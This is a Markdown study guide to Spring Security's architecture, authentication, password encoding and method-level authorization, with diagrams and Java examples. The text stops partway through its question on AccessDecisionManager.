# Spring Security - Comprehensive Conceptual Guide

## Table of Contents
1. [Architecture & Core Components](#architecture--core-components)
2. [Authentication](#authentication)
3. [Authorization](#authorization)
4. [Session Management](#session-management)
5. [CSRF & Security Headers](#csrf--security-headers)
6. [JWT & Token-Based Authentication](#jwt--token-based-authentication)
7. [OAuth2 & OpenID Connect](#oauth2--openid-connect)
8. [Configuration](#configuration)
9. [Best Practices & Advanced](#best-practices--advanced)

---

## Architecture & Core Components

### 1. What is the Spring Security Filter Chain and how does it work?

The Spring Security Filter Chain is a series of servlet filters that intercept HTTP requests before they reach your application. Each filter performs a specific security-related task.

**How it works:**
- When a request comes in, it passes through multiple filters in a specific order
- Each filter can inspect, modify, or reject the request
- Filters can short-circuit the chain (stop further processing)
- If all filters pass, the request reaches your controller

```mermaid
graph LR
    A[HTTP Request] --> B[DelegatingFilterProxy]
    B --> C[FilterChainProxy]
    C --> D[SecurityContextPersistenceFilter]
    D --> E[LogoutFilter]
    E --> F[UsernamePasswordAuthenticationFilter]
    F --> G[BasicAuthenticationFilter]
    G --> H[ExceptionTranslationFilter]
    H --> I[FilterSecurityInterceptor]
    I --> J[DispatcherServlet/Controller]
    
    style A fill:#e1f5ff
    style J fill:#c8e6c9
```

**Key Filter Chain Components:**
- **SecurityContextPersistenceFilter**: Loads/saves SecurityContext between requests
- **LogoutFilter**: Handles logout requests
- **UsernamePasswordAuthenticationFilter**: Processes login form submissions
- **BasicAuthenticationFilter**: Processes HTTP Basic authentication
- **ExceptionTranslationFilter**: Handles security exceptions
- **FilterSecurityInterceptor**: Makes final authorization decisions

---

### 2. Explain the role of the SecurityContext and SecurityContextHolder

**SecurityContext:**
- A container that holds the Authentication object
- Represents the security information for the current thread/user
- Contains details about the authenticated principal

**SecurityContextHolder:**
- A static helper class that provides access to the SecurityContext
- Uses ThreadLocal by default to store the SecurityContext
- Ensures each thread has its own isolated security context

```mermaid
graph TD
    A[SecurityContextHolder] -->|manages| B[SecurityContext]
    B -->|contains| C[Authentication]
    C -->|has| D[Principal]
    C -->|has| E[Credentials]
    C -->|has| F[Authorities/Roles]
    
    G[ThreadLocal Storage] -.->|stores per thread| A
    
    style A fill:#bbdefb
    style B fill:#c5cae9
    style C fill:#d1c4e9
```

**Usage Example:**
```java
// Get current authentication
Authentication auth = SecurityContextHolder.getContext().getAuthentication();

// Get current user
String username = auth.getName();

// Get authorities
Collection<? extends GrantedAuthority> authorities = auth.getAuthorities();

// Check if authenticated
boolean isAuthenticated = auth.isAuthenticated();
```

**Storage Strategies:**
- **MODE_THREADLOCAL** (default): Each thread has its own SecurityContext
- **MODE_INHERITABLETHREADLOCAL**: Child threads inherit parent's SecurityContext
- **MODE_GLOBAL**: Single SecurityContext shared across all threads

---

### 3. What is the DelegatingFilterProxy and why is Spring Security implemented as a servlet filter?

**DelegatingFilterProxy:**
- A servlet filter that acts as a bridge between the servlet container and Spring
- Delegates actual filtering work to a Spring-managed bean
- Registered in web.xml or via ServletContext

```mermaid
graph LR
    A[Servlet Container] --> B[DelegatingFilterProxy<br/>Servlet Filter]
    B -->|delegates to| C[FilterChainProxy<br/>Spring Bean]
    C --> D[Spring Security<br/>Filter Chain]
    
    style A fill:#ffccbc
    style B fill:#fff9c4
    style C fill:#c8e6c9
    style D fill:#b2ebf2
```

**Why use Servlet Filters?**

1. **Early Interception**: Filters run before servlets, allowing security checks before request processing
2. **Framework Agnostic**: Works with any servlet-based application
3. **Standard API**: Uses servlet specification, ensuring compatibility
4. **Request/Response Manipulation**: Can modify requests and responses
5. **Chain of Responsibility**: Multiple filters can be chained together
6. **Spring Integration**: Through DelegatingFilterProxy, security logic can use Spring features (DI, AOP, etc.)

**Why not use Spring Interceptors?**
- Interceptors run after DispatcherServlet processes the request
- Security needs to happen earlier in the request lifecycle
- Filters provide protection even if requests don't reach Spring MVC

---

### 4. How does the FilterChainProxy work and what is its purpose?

**FilterChainProxy** is the central component that manages multiple security filter chains.

**Purpose:**
- Manages all Spring Security filters in a single location
- Routes requests to appropriate security filter chains
- Provides a single entry point for debugging
- Enables different security configurations for different URL patterns

```mermaid
graph TD
    A[FilterChainProxy] --> B{Request Matcher}
    B -->|/api/**| C[API Security Chain<br/>JWT Authentication<br/>Stateless]
    B -->|/admin/**| D[Admin Security Chain<br/>Form Login<br/>CSRF Enabled]
    B -->|/public/**| E[Public Security Chain<br/>Permit All]
    
    C --> F[Filter 1: JWT Validation]
    C --> G[Filter 2: Authorization]
    
    D --> H[Filter 1: Form Login]
    D --> I[Filter 2: CSRF Protection]
    D --> J[Filter 3: Authorization]
    
    style A fill:#ff9800
    style C fill:#4caf50
    style D fill:#2196f3
    style E fill:#9e9e9e
```

**Key Features:**
- **Request Matching**: Uses matchers to determine which chain to use
- **Debugging**: Logs security filter invocations
- **Clearing SecurityContext**: Ensures cleanup after request processing
- **Exception Handling**: Centralizes security exception handling

---

### 5. What's the difference between SecurityContext and Authentication objects?

```mermaid
classDiagram
    class SecurityContext {
        +Authentication getAuthentication()
        +void setAuthentication(Authentication)
    }
    
    class Authentication {
        +Object getPrincipal()
        +Object getCredentials()
        +Collection~GrantedAuthority~ getAuthorities()
        +boolean isAuthenticated()
        +Object getDetails()
    }
    
    class UserDetails {
        +String getUsername()
        +String getPassword()
        +Collection~GrantedAuthority~ getAuthorities()
        +boolean isAccountNonExpired()
        +boolean isAccountNonLocked()
        +boolean isCredentialsNonExpired()
        +boolean isEnabled()
    }
    
    SecurityContext --> Authentication : contains
    Authentication --> UserDetails : principal is usually
```

**SecurityContext:**
- **Container/Holder**: Stores the security information
- **Thread-bound**: Associated with the current execution thread
- **Lifecycle**: Managed by Spring Security filters
- **Purpose**: Provides access to authentication information

**Authentication:**
- **Data Object**: Represents the authenticated user
- **Rich Information**: Contains principal, credentials, authorities, details
- **State**: Has authenticated flag
- **Purpose**: Represents who the user is and what they can do

**Relationship:**
```java
// SecurityContext holds Authentication
SecurityContext context = SecurityContextHolder.getContext();
Authentication authentication = context.getAuthentication();

// Authentication holds user details
Object principal = authentication.getPrincipal(); // Usually UserDetails
Collection<? extends GrantedAuthority> authorities = authentication.getAuthorities();
```

---

## Authentication

### 6. Explain the authentication process flow in Spring Security

```mermaid
sequenceDiagram
    participant User
    participant Filter as Authentication Filter
    participant AM as AuthenticationManager
    participant AP as AuthenticationProvider
    participant UDS as UserDetailsService
    participant SC as SecurityContext
    
    User->>Filter: Submit Credentials
    Filter->>Filter: Create Authentication Token<br/>(unauthenticated)
    Filter->>AM: authenticate(token)
    AM->>AP: authenticate(token)
    AP->>UDS: loadUserByUsername(username)
    UDS-->>AP: UserDetails
    AP->>AP: Validate Password<br/>Check Account Status
    
    alt Authentication Success
        AP-->>AM: Authenticated Token
        AM-->>Filter: Authenticated Token
        Filter->>SC: Set Authentication
        Filter-->>User: Success Response
    else Authentication Failure
        AP-->>AM: AuthenticationException
        AM-->>Filter: AuthenticationException
        Filter-->>User: Error Response (401)
    end
```

**Step-by-Step Process:**

1. **Request Received**: User submits credentials (username/password)

2. **Filter Intercepts**: Authentication filter (e.g., UsernamePasswordAuthenticationFilter) captures the request

3. **Create Authentication Token**: Filter creates an unauthenticated Authentication object
   ```java
   Authentication authRequest = new UsernamePasswordAuthenticationToken(
       username, password);
   ```

4. **Delegate to AuthenticationManager**: Filter passes token to AuthenticationManager

5. **Provider Selection**: AuthenticationManager (usually ProviderManager) finds appropriate AuthenticationProvider

6. **Load User Details**: AuthenticationProvider calls UserDetailsService to load user data

7. **Validate Credentials**: Provider validates password and checks account status

8. **Create Authenticated Token**: If successful, creates fully authenticated Authentication object

9. **Set SecurityContext**: Authenticated token is stored in SecurityContext

10. **Continue Request**: Request proceeds to protected resource

**On Failure:**
- AuthenticationException is thrown
- ExceptionTranslationFilter catches it
- User is redirected to login page or 401 response is sent

---

### 7. What is an AuthenticationManager and how does it relate to AuthenticationProvider?

```mermaid
graph TD
    A[AuthenticationManager Interface] -->|implemented by| B[ProviderManager]
    B -->|delegates to| C[AuthenticationProvider 1<br/>DaoAuthenticationProvider]
    B -->|delegates to| D[AuthenticationProvider 2<br/>LdapAuthenticationProvider]
    B -->|delegates to| E[AuthenticationProvider 3<br/>Custom Provider]
    
    C -->|uses| F[UserDetailsService]
    C -->|uses| G[PasswordEncoder]
    
    B -->|has parent| H[Parent AuthenticationManager]
    
    style A fill:#e1bee7
    style B fill:#ce93d8
    style C fill:#ba68c8
    style D fill:#ba68c8
    style E fill:#ba68c8
```

**AuthenticationManager:**
- **Interface**: Defines contract for authentication processing
- **Single Method**: `Authentication authenticate(Authentication)`
- **Responsibility**: Decides whether authentication is valid
- **Typical Implementation**: ProviderManager

**AuthenticationProvider:**
- **Interface**: Performs specific authentication type
- **Methods**: 
  - `authenticate(Authentication)`: Performs authentication
  - `supports(Class<?>)`: Indicates which Authentication types it handles
- **Multiple Providers**: System can have many providers for different auth methods

**Relationship:**

```java
// AuthenticationManager interface
public interface AuthenticationManager {
    Authentication authenticate(Authentication authentication) 
        throws AuthenticationException;
}

// AuthenticationProvider interface
public interface AuthenticationProvider {
    Authentication authenticate(Authentication authentication)
        throws AuthenticationException;
    
    boolean supports(Class<?> authentication);
}

// ProviderManager delegates to providers
public class ProviderManager implements AuthenticationManager {
    private List<AuthenticationProvider> providers;
    
    public Authentication authenticate(Authentication authentication) {
        for (AuthenticationProvider provider : providers) {
            if (provider.supports(authentication.getClass())) {
                return provider.authenticate(authentication);
            }
        }
        // Try parent or throw exception
    }
}
```

**Common Providers:**
- **DaoAuthenticationProvider**: Database-based authentication
- **LdapAuthenticationProvider**: LDAP authentication
- **JwtAuthenticationProvider**: JWT token validation
- **RememberMeAuthenticationProvider**: Remember-me functionality

---

### 8. What is the difference between Authentication and Authorization?

```mermaid
graph LR
    A[User Request] --> B{Authentication}
    B -->|Who are you?| C[Verify Identity]
    C -->|Valid Credentials| D{Authorization}
    C -->|Invalid| E[401 Unauthorized]
    
    D -->|What can you do?| F[Check Permissions]
    F -->|Has Permission| G[Access Granted]
    F -->|No Permission| H[403 Forbidden]
    
    style B fill:#ff9800
    style D fill:#2196f3
    style E fill:#f44336
    style H fill:#f44336
    style G fill:#4caf50
```

**Authentication:**
- **Question**: "Who are you?"
- **Purpose**: Verify user identity
- **Process**: Validate credentials (username/password, token, certificate)
- **Result**: Establishes user identity
- **HTTP Status on Failure**: 401 Unauthorized
- **Examples**: Login, JWT validation, OAuth token verification

**Authorization:**
- **Question**: "What are you allowed to do?"
- **Purpose**: Determine access rights
- **Process**: Check user permissions/roles against required permissions
- **Result**: Grants or denies access to resources
- **HTTP Status on Failure**: 403 Forbidden
- **Examples**: Role checks, permission validation, ACL evaluation

**Relationship:**
```
Authentication → Authorization → Resource Access

First verify WHO the user is,
Then check WHAT they can access
```

**Code Examples:**

```java
// Authentication - Creating authenticated user
Authentication auth = new UsernamePasswordAuthenticationToken(
    user, password, authorities);
SecurityContextHolder.getContext().setAuthentication(auth);

// Authorization - Checking permissions
@PreAuthorize("hasRole('ADMIN')")
public void deleteUser(Long id) { ... }

@GetMapping("/admin")
public String admin() {
    // Will fail if user doesn't have ADMIN role (403 Forbidden)
}
```

---

### 9. What is a UserDetailsService and when would you implement a custom one?

**UserDetailsService:**
- Core interface for loading user-specific data
- Used by DaoAuthenticationProvider during authentication
- Single method: `UserDetails loadUserByUsername(String username)`

```mermaid
graph TD
    A[DaoAuthenticationProvider] -->|calls| B[UserDetailsService]
    B -->|queries| C[Database/LDAP/Custom]
    C -->|returns| D[UserDetails]
    
    D -->|contains| E[Username]
    D -->|contains| F[Password]
    D -->|contains| G[Authorities]
    D -->|contains| H[Account Status]
    
    style B fill:#4caf50
    style D fill:#2196f3
```

**Interface Definition:**
```java
public interface UserDetailsService {
    UserDetails loadUserByUsername(String username) 
        throws UsernameNotFoundException;
}

public interface UserDetails {
    Collection<? extends GrantedAuthority> getAuthorities();
    String getPassword();
    String getUsername();
    boolean isAccountNonExpired();
    boolean isAccountNonLocked();
    boolean isCredentialsNonExpired();
    boolean isEnabled();
}
```

**When to Implement Custom UserDetailsService:**

1. **Custom User Storage**: Loading users from your specific database schema
2. **Additional User Attributes**: Need to load extra user information
3. **Complex Authority Logic**: Dynamic role/permission assignment
4. **Multiple Data Sources**: Combining user data from multiple sources
5. **Custom User Entity**: Using your own User entity instead of Spring's default

**Custom Implementation Example:**

```java
@Service
public class CustomUserDetailsService implements UserDetailsService {
    
    @Autowired
    private UserRepository userRepository;
    
    @Override
    public UserDetails loadUserByUsername(String username) 
            throws UsernameNotFoundException {
        
        // Load from your custom repository
        User user = userRepository.findByUsername(username)
            .orElseThrow(() -> new UsernameNotFoundException(
                "User not found: " + username));
        
        // Map to Spring Security UserDetails
        return org.springframework.security.core.userdetails.User
            .withUsername(user.getUsername())
            .password(user.getPassword())
            .authorities(getAuthorities(user))
            .accountExpired(!user.isAccountNonExpired())
            .accountLocked(user.isLocked())
            .credentialsExpired(!user.isCredentialsNonExpired())
            .disabled(!user.isEnabled())
            .build();
    }
    
    private Collection<? extends GrantedAuthority> getAuthorities(User user) {
        return user.getRoles().stream()
            .map(role -> new SimpleGrantedAuthority("ROLE_" + role.getName()))
            .collect(Collectors.toList());
    }
}
```

**Benefits of Custom Implementation:**
- Full control over user loading logic
- Integration with your domain model
- Custom caching strategies
- Additional validation logic
- Support for multi-tenancy

---

### 10. How does Spring Security handle password encoding? Why should passwords never be stored in plain text?

```mermaid
graph TD
    A[Plain Password] -->|One-way Hash| B[Encoded Password]
    B -->|Stored in DB| C[Database]
    
    D[Login Attempt] -->|User enters password| E[Plain Password]
    E -->|Hash with same algorithm| F[Generated Hash]
    C -->|Retrieve| G[Stored Hash]
    
    F -->|Compare| H{Match?}
    G -->|Compare| H
    
    H -->|Yes| I[Authentication Success]
    H -->|No| J[Authentication Failure]
    
    style A fill:#ff9800
    style B fill:#4caf50
    style C fill:#2196f3
```

**PasswordEncoder Interface:**

```java
public interface PasswordEncoder {
    String encode(CharSequence rawPassword);
    boolean matches(CharSequence rawPassword, String encodedPassword);
    default boolean upgradeEncoding(String encodedPassword) {
        return false;
    }
}
```

**Common Password Encoders:**

1. **BCryptPasswordEncoder** (Recommended)
   - Uses BCrypt strong hashing function
   - Built-in salt generation
   - Configurable strength (work factor)
   ```java
   PasswordEncoder encoder = new BCryptPasswordEncoder(12); // strength = 12
   ```

2. **Argon2PasswordEncoder** (Most Secure)
   - Winner of Password Hashing Competition
   - Resistant to GPU attacks
   ```java
   PasswordEncoder encoder = new Argon2PasswordEncoder();
   ```

3. **PBKDF2PasswordEncoder**
   - NIST recommended
   - Configurable iterations
   ```java
   PasswordEncoder encoder = new Pbkdf2PasswordEncoder();
   ```

4. **SCryptPasswordEncoder**
   - Memory-intensive
   - Good GPU resistance
   ```java
   PasswordEncoder encoder = new SCryptPasswordEncoder();
   ```

**DelegatingPasswordEncoder** (Default in Spring Security 5.0+):
```java
// Uses {id}encodedPassword format
// Example: {bcrypt}$2a$10$dXJ3SW6G7P50lGmMkkmwe...

PasswordEncoder passwordEncoder = 
    PasswordEncoderFactories.createDelegatingPasswordEncoder();

// Encoded format: {bcrypt}hashed_password
// Allows upgrading encoding algorithms without breaking existing passwords
```

**Why Never Store Plain Text Passwords:**

1. **Database Breach Risk**
   - If database is compromised, all passwords are exposed
   - Attackers gain immediate access to all accounts
   - Users who reuse passwords are vulnerable across multiple services

2. **Insider Threat**
   - Prevents admins/developers from seeing passwords
   - Reduces liability and trust issues

3. **Legal/Compliance Requirements**
   - GDPR, PCI-DSS, HIPAA require password protection
   - Fines and legal consequences for breaches

4. **Credential Stuffing Attacks**
   - Stolen passwords used on other services
   - Users often reuse passwords

5. **Social Engineering**
   - Knowledge of passwords enables targeted attacks
   - Impersonation becomes easier

**Proper Password Handling:**

```java
@Configuration
public class SecurityConfig {
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder();
    }
    
    @Bean
    public UserDetailsService userDetailsService(PasswordEncoder encoder) {
        UserDetails user = User.builder()
            .username("user")
            .password(encoder.encode("password")) // Encode password
            .roles("USER")
            .build();
        return new InMemoryUserDetailsManager(user);
    }
}

// Registration process
public void registerUser(String username, String plainPassword) {
    String encodedPassword = passwordEncoder.encode(plainPassword);
    User user = new User(username, encodedPassword);
    userRepository.save(user);
}

// Authentication process (handled automatically by Spring Security)
// 1. User submits plain password
// 2. Spring Security loads encoded password from UserDetailsService
// 3. PasswordEncoder.matches(plainPassword, encodedPassword) is called
// 4. If match, authentication succeeds
```

**Password Encoding Best Practices:**
- Always use adaptive hashing (BCrypt, Argon2, PBKDF2)
- Use sufficient work factor/iterations
- Let the algorithm handle salt generation
- Never decrypt passwords (only verify matches)
- Use DelegatingPasswordEncoder for algorithm flexibility
- Enforce strong password policies

---

### 11. What is the ProviderManager and how does it delegate authentication?

**ProviderManager** is the most common implementation of AuthenticationManager that delegates to multiple AuthenticationProviders.

```mermaid
graph TD
    A[ProviderManager] -->|maintains list of| B[AuthenticationProvider List]
    
    B --> C[Provider 1: DaoAuthenticationProvider]
    B --> D[Provider 2: LdapAuthenticationProvider]
    B --> E[Provider 3: JwtAuthenticationProvider]
    B --> F[Provider N: Custom Provider]
    
    A -->|has optional| G[Parent ProviderManager]
    
    H[Authentication Request] --> A
    A -->|iterate through providers| I{Provider.supports?}
    I -->|Yes| J[Provider.authenticate]
    I -->|No| K[Try Next Provider]
    
    J -->|Success| L[Return Authentication]
    J -->|Failure| M[AuthenticationException]
    K -->|All providers tried| N[Try Parent]
    N -->|No parent or failed| M
    
    style A fill:#ff9800
    style B fill:#ffb74d
    style L fill:#4caf50
    style M fill:#f44336
```

**How Delegation Works:**

1. **Provider Iteration**: ProviderManager loops through its list of AuthenticationProviders

2. **Support Check**: For each provider, calls `supports(Authentication.class)` to see if it can handle the authentication type

3. **Authentication Attempt**: If supported, calls `authenticate(Authentication)`

4. **Success Handling**: If authentication succeeds, returns the authenticated token immediately

5. **Failure Handling**: If provider throws AuthenticationException, continues to next provider

6. **Parent Delegation**: If no provider succeeds, delegates to parent ProviderManager (if configured)

7. **Final Result**: Returns successful authentication or throws exception

**Code Example:**

```java
@Configuration
public class SecurityConfig {
    
    @Bean
    public AuthenticationManager authenticationManager(
            UserDetailsService userDetailsService,
            PasswordEncoder passwordEncoder) {
        
        // Create providers
        DaoAuthenticationProvider daoProvider = new DaoAuthenticationProvider();
        daoProvider.setUserDetailsService(userDetailsService);
        daoProvider.setPasswordEncoder(passwordEncoder);
        
        // Custom provider example
        CustomAuthenticationProvider customProvider = 
            new CustomAuthenticationProvider();
        
        // Create ProviderManager with multiple providers
        return new ProviderManager(
            Arrays.asList(daoProvider, customProvider)
        );
    }
}

// Custom provider example
public class CustomAuthenticationProvider implements AuthenticationProvider {
    
    @Override
    public Authentication authenticate(Authentication authentication) 
            throws AuthenticationException {
        
        String username = authentication.getName();
        String password = authentication.getCredentials().toString();
        
        // Custom authentication logic
        if (customValidation(username, password)) {
            return new UsernamePasswordAuthenticationToken(
                username, password, getAuthorities(username));
        }
        
        throw new BadCredentialsException("Authentication failed");
    }
    
    @Override
    public boolean supports(Class<?> authentication) {
        return UsernamePasswordAuthenticationToken.class
            .isAssignableFrom(authentication);
    }
}
```

**Key Features:**

1. **Multiple Authentication Methods**: Support different authentication mechanisms simultaneously
2. **Provider Ordering**: Providers are tried in order (first match wins)
3. **Exception Aggregation**: Collects exceptions from all providers
4. **Parent Chaining**: Allows hierarchical authentication configurations
5. **Erasing Credentials**: Optionally erases credentials from Authentication after successful authentication

**Parent ProviderManager Use Case:**
```java
// Global parent for common authentication
ProviderManager parentManager = new ProviderManager(
    List.of(globalAuthProvider)
);

// Specific ProviderManager for API endpoints
ProviderManager apiManager = new ProviderManager(
    List.of(jwtProvider, apiKeyProvider),
    parentManager  // Falls back to parent if no provider succeeds
);
```

---

## Authorization

### 12. What are GrantedAuthority and how do they differ from roles?

```mermaid
graph TD
    A[GrantedAuthority Interface] -->|implemented by| B[SimpleGrantedAuthority]
    
    C[User] -->|has many| D[GrantedAuthorities]
    
    D --> E[ROLE_ADMIN]
    D --> F[ROLE_USER]
    D --> G[READ_PRIVILEGE]
    D --> H[WRITE_PRIVILEGE]
    D --> I[DELETE_PRIVILEGE]
    
    E -.->|is a| J[Role]
    F -.->|is a| J
    G -.->|is a| K[Permission/Authority]
    H -.->|is a| K
    I -.->|is a| K
    
    style A fill:#e1bee7
    style J fill:#ffb74d
    style K fill:#4fc3f7
```

**GrantedAuthority:**
- **Interface**: Represents a permission/authority granted to an Authentication
- **String-based**: Contains a string representation of the authority
- **Granular**: Can represent any level of permission

```java
public interface GrantedAuthority {
    String getAuthority();
}

// Usage
GrantedAuthority authority = new SimpleGrantedAuthority("READ_PRIVILEGE");
```

**Roles vs Authorities:**

| Aspect | Roles | Authorities/Permissions |
|--------|-------|------------------------|
| **Prefix** | Uses `ROLE_` prefix by convention | No specific prefix |
| **Granularity** | Coarse-grained (high level) | Fine-grained (specific actions) |
| **Example** | `ROLE_ADMIN`, `ROLE_USER` | `READ_PRIVILEGE`, `WRITE_PRIVILEGE` |
| **Spring Security Methods** | `hasRole('ADMIN')` | `hasAuthority('READ_PRIVILEGE')` |
| **Typical Usage** | User categories/groups | Specific permissions |

**Key Differences:**

1. **Naming Convention:**
```java
// Role - Spring adds ROLE_ prefix automatically
@PreAuthorize("hasRole('ADMIN')")  // Checks for ROLE_ADMIN

// Authority - Use full name
@PreAuthorize("hasAuthority('ROLE_ADMIN')")  // Must include ROLE_ prefix

// In database/code
authorities.add(new SimpleGrantedAuthority("ROLE_ADMIN")); // Store with prefix
```

2. **Hierarchical vs Flat:**
```java
// Roles (coarse-grained)
ROLE_ADMIN → Can do everything
ROLE_MANAGER → Can manage users
ROLE_USER → Basic access

// Authorities (fine-grained)
READ_USER
WRITE_USER
DELETE_USER
READ_REPORT
WRITE_REPORT
```

3. **Usage in Code:**
```java
// Role-based
@PreAuthorize("hasRole('ADMIN') or hasRole('MANAGER')")
public void manageUsers() { }

// Authority-based (more specific)
@PreAuthorize("hasAuthority('DELETE_USER')")
public void deleteUser(Long id) { }

// Combined
@PreAuthorize("hasRole('ADMIN') and hasAuthority('DELETE_PRIVILEGE')")
public void deleteImportantData() { }
```

**Role Hierarchy Example:**
```java
@Bean
public RoleHierarchy roleHierarchy() {
    RoleHierarchyImpl hierarchy = new RoleHierarchyImpl();
    hierarchy.setHierarchy(
        "ROLE_ADMIN > ROLE_MANAGER\n" +
        "ROLE_MANAGER > ROLE_USER"
    );
    return hierarchy;
}

// Now ROLE_ADMIN automatically has ROLE_MANAGER and ROLE_USER privileges
```

**Best Practices:**

1. **Use Roles for User Categories:**
```java
ROLE_ADMIN
ROLE_CUSTOMER
ROLE_VENDOR
ROLE_EMPLOYEE
```

2. **Use Authorities for Specific Permissions:**
```java
PRODUCT_READ
PRODUCT_WRITE
ORDER_PROCESS
INVOICE_GENERATE
```

3. **Combine Both:**
```java
@Entity
public class User {
    @ManyToMany
    private Set<Role> roles;  // ADMIN, USER, MANAGER
    
    @ManyToMany
    private Set<Permission> permissions;  // Specific permissions
}

// Authority composition
List<GrantedAuthority> authorities = new ArrayList<>();
// Add roles
authorities.add(new SimpleGrantedAuthority("ROLE_" + role.getName()));
// Add permissions
authorities.add(new SimpleGrantedAuthority(permission.getName()));
```

---

### 13. Explain method-level security annotations

Method-level security allows you to secure individual methods with annotations. Different annotations provide different capabilities.

```mermaid
graph TD
    A[Method Security Annotations] --> B[@PreAuthorize]
    A --> C[@PostAuthorize]
    A --> D[@Secured]
    A --> E[@RolesAllowed]
    
    B --> F[Before Method<br/>SpEL Support<br/>Most Powerful]
    C --> G[After Method<br/>Access Return Value<br/>SpEL Support]
    D --> H[Before Method<br/>Role-based Only<br/>Simple]
    E --> I[Before Method<br/>JSR-250 Standard<br/>Role-based]
    
    style B fill:#4caf50
    style C fill:#2196f3
    style D fill:#ff9800
    style E fill:#9c27b0
```

**Enabling Method Security:**
```java
@Configuration
@EnableGlobalMethodSecurity(
    prePostEnabled = true,   // Enables @PreAuthorize, @PostAuthorize
    securedEnabled = true,   // Enables @Secured
    jsr250Enabled = true     // Enables @RolesAllowed
)
public class MethodSecurityConfig {
}

// Or with newer Spring Security 6.x
@Configuration
@EnableMethodSecurity(
    prePostEnabled = true,
    securedEnabled = true,
    jsr250Enabled = true
)
public class MethodSecurityConfig {
}
```

### @PreAuthorize

**Most powerful and flexible** - Evaluated before method execution using SpEL (Spring Expression Language).

```java
// Role-based
@PreAuthorize("hasRole('ADMIN')")
public void deleteUser(Long userId) { }

// Authority-based
@PreAuthorize("hasAuthority('DELETE_USER')")
public void deleteUser(Long userId) { }

// Multiple roles (OR)
@PreAuthorize("hasRole('ADMIN') or hasRole('MANAGER')")
public void manageUsers() { }

// Multiple roles (AND)
@PreAuthorize("hasRole('ADMIN') and hasAuthority('WRITE_PRIVILEGE')")
public void criticalOperation() { }

// Access method parameters
@PreAuthorize("#userId == authentication.principal.id")
public void updateProfile(Long userId, ProfileDTO profile) { }

// Complex SpEL expressions
@PreAuthorize("hasRole('ADMIN') or #order.user.id == authentication.principal.id")
public void cancelOrder(Order order) { }

// Check object properties
@PreAuthorize("@permissionService.canAccess(authentication, #documentId)")
public Document getDocument(Long documentId) { }

// Anonymous users
@PreAuthorize("isAnonymous()")
public void publicMethod() { }

// Authenticated users
@PreAuthorize("isAuthenticated()")
public void authenticatedMethod() { }
```

### @PostAuthorize

Evaluated **after** method execution - can access return value. Useful for filtering results based on content.

```java
// Check returned object properties
@PostAuthorize("returnObject.author == authentication.principal.username")
public Document getDocument(Long id) {
    return documentRepository.findById(id);
}

// Ensure returned data belongs to user
@PostAuthorize("returnObject.userId == authentication.principal.id")
public Order getOrder(Long orderId) {
    return orderRepository.findById(orderId);
}

// Multiple conditions
@PostAuthorize("hasRole('ADMIN') or returnObject.owner == authentication.name")
public Report getReport(Long reportId) {
    return reportRepository.findById(reportId);
}
```

**Warning:** Method still executes even if authorization fails after - use with caution for operations with side effects.

### @Secured

**Simple, role-based** only. No SpEL support.

```java
// Single role
@Secured("ROLE_ADMIN")
public void adminOperation() { }

// Multiple roles (OR logic)
@Secured({"ROLE_ADMIN", "ROLE_MANAGER"})
public void managementOperation() { }

// Must include ROLE_ prefix
@Secured("ROLE_USER")
public void userOperation() { }
```

**Limitations:**
- No SpEL expressions
- Only role checking
- Cannot access method parameters or return values
- Cannot combine with AND logic

### @RolesAllowed

**JSR-250 standard annotation** - Similar to @Secured but standard Java.

```java
// Single role (no ROLE_ prefix needed)
@RolesAllowed("ADMIN")
public void adminOperation() { }

// Multiple roles (OR logic)
@RolesAllowed({"ADMIN", "MANAGER"})
public void managementOperation() { }

// Standard Java EE annotation
@RolesAllowed("USER")
public void userOperation() { }
```

**Comparison Table:**

| Feature | @PreAuthorize | @PostAuthorize | @Secured | @RolesAllowed |
|---------|---------------|----------------|----------|---------------|
| **SpEL Support** | ✅ Yes | ✅ Yes | ❌ No | ❌ No |
| **Execution Timing** | Before | After | Before | Before |
| **Method Parameters** | ✅ Access | ✅ Access | ❌ No | ❌ No |
| **Return Value** | ❌ No | ✅ Access | ❌ No | ❌ No |
| **Complex Logic** | ✅ Yes | ✅ Yes | ❌ No | ❌ No |
| **Standard** | Spring | Spring | Spring | JSR-250 |
| **ROLE_ Prefix** | Auto | Auto | Required | Not required |

**When to Use Each:**

1. **@PreAuthorize** - Default choice for most scenarios
   - Need complex logic
   - Need to access method parameters
   - Need both roles and authorities
   - Most flexible

2. **@PostAuthorize** - When authorization depends on result
   - Filtering based on returned data
   - Checking object ownership after retrieval
   - Be careful with side effects

3. **@Secured** - Legacy code or simple role checks
   - Simple role-based security
   - No SpEL needed
   - Backwards compatibility

4. **@RolesAllowed** - Standards compliance
   - Java EE compatibility
   - Simple role checks
   - Portability across frameworks

**Advanced Examples:**

```java
// Custom security expression
@PreAuthorize("@securityService.hasPermission(authentication, #projectId, 'PROJECT', 'READ')")
public Project getProject(Long projectId) { }

// Combining multiple checks
@PreAuthorize(
    "hasRole('ADMIN') or " +
    "(hasRole('MANAGER') and #department == authentication.principal.department) or " +
    "#userId == authentication.principal.id"
)
public void updateUserSalary(Long userId, String department, BigDecimal salary) { }

// Post-filter collection results
@PostFilter("filterObject.department == authentication.principal.department")
public List<Employee> getAllEmployees() { }

// Pre-filter collection parameters
@PreFilter("filterObject.status == 'PENDING'")
public void processOrders(List<Order> orders) { }
```

---

### 14. What is the AccessDecisionManager and how does it work with AccessDecisionVoters?

The AccessDecisionManager makes final authorization decisions by consulting multiple AccessDecisionVoters.

```mermaid
graph TD
    A[FilterSecurityInterceptor] -->|Request Access Decision| B[AccessDecisionManager]
    
    B --> C{Implementation Type}
    C -->|Default| D[AffirmativeBased]
    C --> E[ConsensusBased]
    C --> F[UnanimousBased]
    
    D -->|consults| G[AccessDecisionVoter List]
    E -->|consults| G
    F -->|consults| G
    
    G --> H[RoleVoter]
    G --> I[AuthenticatedVoter]
    G --> J[WebExpressionVoter]
    G --> K[Custom Voter]
    
    H -->|vote| L{Vote Results}
    I -->|vote| L
    J -->|vote| L
    K -->|vote| L
    
    L -->|ACCESS_GRANTED = 1| M[Grant Access]
    L -->|ACCESS_DENIED = -1| N[Deny Access]
    L -->|ACCESS_ABSTAIN = 0| O[No Opinion]
    
    D -->|Strategy: At least one GRANTED| P[Decision]
    E -->|Strategy: Majority wins| P
    F -->|Strategy: All must GRANT| P
    
    style B fill:#ff9800
    style G fill:#4caf50
    style L fill:#2196f3
```

**AccessDecisionManager Interface:**
```java
public interface AccessDecisionManager {
    void decide(
        Authentication authentication,
        Object secureObject,
        Collection<ConfigAttribute> configAttributes
    ) throws AccessDeniedException;
    
